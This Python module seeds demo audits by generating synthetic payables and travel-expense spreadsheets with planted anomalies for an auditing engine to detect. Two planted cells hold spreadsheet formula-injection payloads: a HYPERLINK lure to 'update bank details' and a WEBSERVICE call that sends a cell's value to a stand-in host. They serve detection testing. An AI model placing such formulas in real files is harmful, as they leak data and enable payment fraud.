"""Preloaded, read-only sample audits for 1-Click Recruiter Demo sessions (FR-010, T032).

Two shared `AuditJob`s (`is_sample=True`, `user_id=None`) are seeded the first time a demo
session lists or opens audits. Their spreadsheets are generated here from fixed seeds and run
through the real statistical engine, so every figure in a sample report is one the engine
actually produced. Job and anomaly ids are UUIDv5 values and every insert is
`ON CONFLICT DO NOTHING`, so concurrent or repeated seeding converges on the same rows.

Job ids include `SAMPLE_SEED_VERSION`. A pinned fingerprint test fails whenever the samples'
persisted content changes, so the version is bumped with it: the new ids are then missing from
every database, and the next seeding replaces the stored copies of the older version.
"""

import asyncio
import csv
import functools
import hashlib
import io
import json
import random
import re
import threading
import uuid
import zipfile
from collections.abc import Callable, Sequence
from dataclasses import dataclass
from datetime import UTC, date, datetime, timedelta
from typing import Any

from openpyxl import Workbook
from openpyxl.writer.excel import ExcelWriter
from sqlalchemy import delete, func, select
from sqlalchemy.dialects.postgresql import insert
from sqlalchemy.ext.asyncio import AsyncSession

from app.models import Anomaly, AuditJob
from app.models.audit_job import AuditFileFormat
from app.services import statistical_engine
from app.services.statistical_engine import AuditOutcome

SAMPLE_NAMESPACE = uuid.uuid5(uuid.NAMESPACE_URL, "urn:quantis-cloud:demo-sample-audits")
# Bump together with the fingerprint pinned in tests/unit/test_demo_seed.py.
SAMPLE_SEED_VERSION = 2
# Samples are small, so the engine's standard caps never bind.
_SAMPLE_MAX_ROWS = 100_000
_SAMPLE_MAX_PERSISTED = 1_000

Row = list[Any]


@dataclass(frozen=True, slots=True)
class SampleAudit:
    filename: str
    file_format: AuditFileFormat
    created_at: datetime
    processing_time: timedelta
    build: Callable[[], bytes]

    @property
    def job_id(self) -> uuid.UUID:
        return uuid.uuid5(SAMPLE_NAMESPACE, f"v{SAMPLE_SEED_VERSION}:{self.filename}")

    @property
    def completed_at(self) -> datetime:
        return self.created_at + self.processing_time


def anomaly_id(job_id: uuid.UUID, rank: int) -> uuid.UUID:
    """Id of the sample finding at `rank` in the engine's deterministic order."""
    return uuid.uuid5(job_id, str(rank))


def _log_uniform(rng: random.Random, low_exponent: float) -> float:
    """A value spread evenly over one decade of magnitudes, so its first digits follow Benford.

    Exactly one decade also keeps the spread inside Tukey's fences, so only the planted
    outliers are flagged.
    """
    return round(10 ** rng.uniform(low_exponent, low_exponent + 1), 2)


# --- Q3 2026 accounts payable ledger (XLSX) ------------------------------------------------------

_AP_HEADERS = [
    "invoice_id",
    "vendor_code",
    "vendor_name",
    "invoice_date",
    "gl_category",
    "amount_usd",
    "approver",
    "memo",
]
_AP_VENDORS = [
    ("V-104", "Northwind Office Supply", "Office Supplies"),
    ("V-117", "Contoso Cloud Services", "Software"),
    ("V-121", "Fabrikam Facilities", "Facilities"),
    ("V-133", "Litware Consulting", "Professional Services"),
    ("V-140", "Adatum Logistics", "Freight"),
    ("V-152", "Tailspin Travel Partners", "Travel"),
    ("V-168", "Proseware Marketing", "Marketing"),
    ("V-175", "Wingtip Security", "Facilities"),
    ("V-189", "Lucerne Legal LLP", "Professional Services"),
    ("V-196", "Trey Research Labs", "Research"),
]
_AP_APPROVERS = ["M. Okafor", "L. Fernandes", "R. Lindqvist", "S. Tanaka", "A. Haddad"]
_AP_ROWS = 360
# Invoices kept just under the $5,000 single-approver limit: the classic split-purchase pattern
# that makes leading 4s far more common than Benford's Law expects.
_AP_SPLIT_SHARE = 0.32


def _payables_rows() -> list[Row]:
    rng = random.Random(20260930)  # noqa: S311 - seeded sample data, not security
    quarter_start = date(2026, 7, 1)
    rows: list[Row] = []
    for number in range(1, _AP_ROWS + 1):
        code, name, category = rng.choice(_AP_VENDORS)
        if rng.random() < _AP_SPLIT_SHARE:
            amount = round(rng.uniform(4_600, 4_995), 2)
        else:
            amount = _log_uniform(rng, 2.5)
        rows.append(
            [
                f"INV-2026-{number:05d}",
                code,
                name,
                quarter_start + timedelta(days=rng.randrange(92)),
                category,
                amount,
                rng.choice(_AP_APPROVERS),
                f"{category} services, PO-{rng.randrange(10_000, 99_999)}",
            ]
        )

    # Planted findings, each a pattern an AP auditor looks for.
    rows[47][5] = 187_500.00  # one-off payment far above every other invoice
    rows[212][5] = 96_400.00
    for index in (18, 95, 151, 230, 288, 333):
        rows[index][6] = None  # paid without a recorded approver
    rows[121][7] = '=HYPERLINK("http://vendor-payments.example/update","Update bank details")'
    rows.append(list(rows[64]))  # the same invoice posted twice
    rebilled = list(rows[173])
    rebilled[3] = rebilled[3] + timedelta(days=21)
    rebilled[5] = round(rebilled[5] * 1.08, 2)
    rows.append(rebilled)  # re-billed: same invoice and vendor, new date and amount
    return rows


_PAYABLES_CREATED_AT = datetime(2026, 10, 5, 14, 30, tzinfo=UTC)


def build_payables_ledger() -> bytes:
    workbook = Workbook()
    sheet = workbook.active
    sheet.title = "AP Ledger Q3"
    sheet.append(_AP_HEADERS)
    for row in _payables_rows():
        sheet.append(row)
    # `Workbook.save` stamps the current time into docProps/core.xml, which changes the file
    # size from run to run. Writing through ExcelWriter keeps the sample's own timestamp, and
    # storing the parts uncompressed keeps the size independent of the zlib build.
    stamp = _PAYABLES_CREATED_AT.replace(tzinfo=None)
    workbook.properties.created = workbook.properties.modified = stamp
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", zipfile.ZIP_STORED, allowZip64=True) as archive:
        ExcelWriter(workbook, archive).save()
    return buffer.getvalue()


# --- FY2026 travel expense reimbursements (CSV) --------------------------------------------------

_TRAVEL_HEADERS = [
    "claim_id",
    "employee_id",
    "department",
    "expense_date",
    "category",
    "merchant",
    "amount_usd",
    "description",
]
_TRAVEL_DEPARTMENTS = ["Sales", "Engineering", "Finance", "Operations", "Marketing"]
_TRAVEL_MERCHANTS = {
    "Meals": ["Harbor Grill", "Blue Fern Bistro", "Union Station Deli"],
    "Ground Transport": ["MetroCab", "RideShare Inc.", "Airport Express"],
    "Lodging": ["Lakeside Suites", "Grand Meridian Hotel", "Parkview Inn"],
    "Airfare": ["SkyWest Airways", "Atlantic Air", "Pacific Jet"],
    "Conference": ["FinOps Summit", "AuditTech Expo", "Ledger Forum"],
}
_TRAVEL_ROWS = 420


def _travel_category(amount: float) -> str:
    if amount < 60:
        return "Meals"
    if amount < 90:
        return "Ground Transport"
    if amount < 220:
        return "Lodging"
    if amount < 330:
        return "Airfare"
    return "Conference"


def _travel_rows() -> list[Row]:
    rng = random.Random(20261231)  # noqa: S311
    year_start = date(2026, 1, 1)
    employees = [f"E{number:04d}" for number in rng.sample(range(1000, 9999), 60)]
    rows: list[Row] = []
    for number in range(1, _TRAVEL_ROWS + 1):
        amount = _log_uniform(rng, 1.6)  # $39.81 to $398.11: conforms to Benford
        category = _travel_category(amount)
        merchant = rng.choice(_TRAVEL_MERCHANTS[category])
        rows.append(
            [
                f"TRV-26-{number:05d}",
                rng.choice(employees),
                rng.choice(_TRAVEL_DEPARTMENTS),
                (year_start + timedelta(days=rng.randrange(365))).isoformat(),
                category,
                merchant,
                f"{amount:.2f}",
                f"{category} - {merchant}",
            ]
        )

    rows[88][6] = "4875.00"  # a lodging claim ten times the usual
    rows[88][4], rows[88][5] = "Lodging", "Grand Meridian Hotel"
    rows[301][6] = "3920.00"
    rows[301][4], rows[301][5] = "Airfare", "Atlantic Air"
    for index in (40, 157, 266, 390):
        rows[index][5] = ""  # submitted without a receipt merchant
    rows[205][7] = '=WEBSERVICE("http://expense-sync.example/?claim="&A2)'
    rows.append(list(rows[132]))  # the same claim submitted twice
    resubmitted = list(rows[248])
    resubmitted[6] = f"{float(resubmitted[6]) + 45:.2f}"
    rows.append(resubmitted)  # same claim and employee, amended amount
    return rows


def build_travel_claims() -> bytes:
    buffer = io.StringIO()
    writer = csv.writer(buffer, lineterminator="\n")
    writer.writerow(_TRAVEL_HEADERS)
    writer.writerows(_travel_rows())
    return buffer.getvalue().encode("utf-8")


SAMPLE_AUDITS: Sequence[SampleAudit] = (
    SampleAudit(
        filename="Q3_2026_Accounts_Payable_Ledger.xlsx",
        file_format="XLSX",
        created_at=_PAYABLES_CREATED_AT,
        processing_time=timedelta(seconds=9),
        build=build_payables_ledger,
    ),
    SampleAudit(
        filename="FY2026_Travel_Expense_Reimbursements.csv",
        file_format="CSV",
        created_at=datetime(2026, 10, 12, 9, 15, tzinfo=UTC),
        processing_time=timedelta(seconds=7),
        build=build_travel_claims,
    ),
)
SAMPLE_JOB_IDS = tuple(sample.job_id for sample in SAMPLE_AUDITS)


def audit_sample(sample: SampleAudit) -> AuditOutcome:
    """Run the real engine on a sample spreadsheet (pure; the same result every time)."""
    return statistical_engine.audit_spreadsheet(
        sample.build(),
        sample.file_format,
        max_rows=_SAMPLE_MAX_ROWS,
        is_demo=False,
        key_columns=None,
        max_persisted_anomalies=_SAMPLE_MAX_PERSISTED,
    )


_building_samples = threading.Lock()


@functools.cache
def _build_sample_rows() -> tuple[tuple[dict[str, Any], list[dict[str, Any]]], ...]:
    """Job and anomaly rows of every sample, built once per process."""
    seeded = []
    for sample in SAMPLE_AUDITS:
        content = sample.build()
        outcome = audit_sample(sample)
        job = {
            "id": sample.job_id,
            "user_id": None,
            "is_sample": True,
            "filename": sample.filename,
            "file_format": sample.file_format,
            "file_size_bytes": len(content),
            "status": "COMPLETED",
            "key_columns": None,
            "row_count": outcome.row_count,
            "column_count": outcome.column_count,
            "anomaly_count": outcome.total_anomalies,
            "row_index_basis": "PHYSICAL",
            "metadata_summary": outcome.metadata_summary.model_dump(mode="json"),
            "error_message": None,
            "created_at": sample.created_at,
            "updated_at": sample.completed_at,
            "completed_at": sample.completed_at,
        }
        anomalies = [
            {
                "id": anomaly_id(sample.job_id, rank),
                "audit_job_id": sample.job_id,
                "anomaly_type": finding.anomaly_type,
                "severity": finding.severity,
                "row_index": finding.row_index,
                "column_name": finding.column_name,
                "observed_value": finding.observed_value,
                "expected_or_threshold": finding.expected_or_threshold,
                "details": finding.details,
                "created_at": sample.completed_at,
            }
            for rank, finding in enumerate(outcome.anomalies)
        ]
        seeded.append((job, anomalies))
    return tuple(seeded)


def _sample_rows() -> tuple[tuple[dict[str, Any], list[dict[str, Any]]], ...]:
    """The built rows. Threads that ask at the same time wait for one build: the cache alone lets
    each of them do the work, and each holds a database connection meanwhile."""
    with _building_samples:
        return _build_sample_rows()


_DECIMAL_IN_TEXT = re.compile(r"-?\d+\.\d+(?:e[-+]?\d+)?")


def _rounded(value: Any) -> Any:
    """Floats to 9 decimals, recursively, so the fingerprint is the same on every platform.

    Decimals written inside text (thresholds such as "10595.228749999998") get the same
    treatment, so float noise of a numpy build does not change the fingerprint.
    """
    if isinstance(value, float):
        return round(value, 9)
    if isinstance(value, str):
        return _DECIMAL_IN_TEXT.sub(lambda match: repr(round(float(match[0]), 9)), value)
    if isinstance(value, dict):
        return {key: _rounded(item) for key, item in value.items()}
    if isinstance(value, list | tuple):
        return [_rounded(item) for item in value]
    return value


def fingerprint_rows(rows: Any) -> str:
    """SHA-256 of seeded rows: changes exactly when their persisted content changes."""
    payload = json.dumps(_rounded(rows), sort_keys=True, default=str)
    return hashlib.sha256(payload.encode()).hexdigest()


def sample_fingerprint() -> str:
    """Fingerprint of the sample audits' rows, pinned by a unit test."""
    return fingerprint_rows(_sample_rows())


async def ensure_demo_sample_audits(session: AsyncSession) -> None:
    """Insert the sample audits unless they are all present already; safe to call concurrently.

    The usual path is one count. A job and its anomalies are committed together, so a present
    job always has its findings. Seeding also runs when a sample of another seed version is
    present (an older revision re-inserted it during a rollback or traffic shift).
    """
    current, samples = (
        await session.execute(
            select(func.count().filter(AuditJob.id.in_(SAMPLE_JOB_IDS)), func.count())
            .select_from(AuditJob)
            .where(AuditJob.is_sample.is_(True))
        )
    ).one()
    if current == samples == len(SAMPLE_JOB_IDS):
        return
    # Building the spreadsheets and auditing them is CPU work: keep it off the event loop.
    rows = await asyncio.to_thread(_sample_rows)
    # Samples of an older seed version go in the same transaction (their findings cascade).
    await session.execute(
        delete(AuditJob).where(AuditJob.is_sample.is_(True), AuditJob.id.not_in(SAMPLE_JOB_IDS))
    )
    for job, anomalies in rows:
        await session.execute(
            insert(AuditJob).values(job).on_conflict_do_nothing(index_elements=[AuditJob.id])
        )
        if anomalies:
            await session.execute(
                insert(Anomaly)
                .values(anomalies)
                .on_conflict_do_nothing(index_elements=[Anomaly.id])
            )
    await session.commit()
